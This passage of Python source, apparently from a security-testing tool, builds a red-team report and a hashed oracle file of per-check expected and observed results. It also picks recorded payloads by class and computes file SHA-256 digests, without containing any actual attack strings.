        },
    }
    validate_redteam_report(report)
    write_json(directory, "redteam-report.json", report)
    report_sha = _file_sha(directory / "redteam-report.json")
    oracle = {
        "schema_version": SCHEMA_REDTEAM_ORACLE,
        "report_id": report_id,
        "report_sha256": report_sha,
        "checks": [
            {
                "id": check["id"],
                "kind": check["kind"],
                "expected": (
                    next((item.expected for item in results if item.check_id == check["id"]), "")
                    or "non-destructive invariant"
                )[:2048],
                "observed": (
                    next((item.observed for item in results if item.check_id == check["id"]), "")
                    or check["verdict"]
                )[:2048],
            }
            for check in checks
        ],
    }
    validate_redteam_oracle(oracle)
    write_json(directory, "redteam-oracle.json", oracle)
    return report


def _candidate_payload(observations: Iterable[Observation], payload_class: str) -> str:
    for observation in observations:
        if observation.payload_class == payload_class and observation.signal not in {"baseline", "network_error"}:
            return observation.payload
    return CONTROL_VALUE


def _engine_identity() -> dict[str, Any]:
    try:
        from core.infra.build_info import BASE_VERSION, get_build_id

        return {"version": str(BASE_VERSION), "build_id": int(get_build_id())}
    except Exception:  # pragma: no cover - 运行身份缺失时如实降级
        return {"version": "0.0.0", "build_id": 0}


def _file_sha(path: Path) -> str:
    digest = hashlib.sha256()
    with path.open("rb") as handle:
        for chunk in iter(lambda: handle.read(1024 * 1024), b""):
            digest.update(chunk)
    return digest.hexdigest()
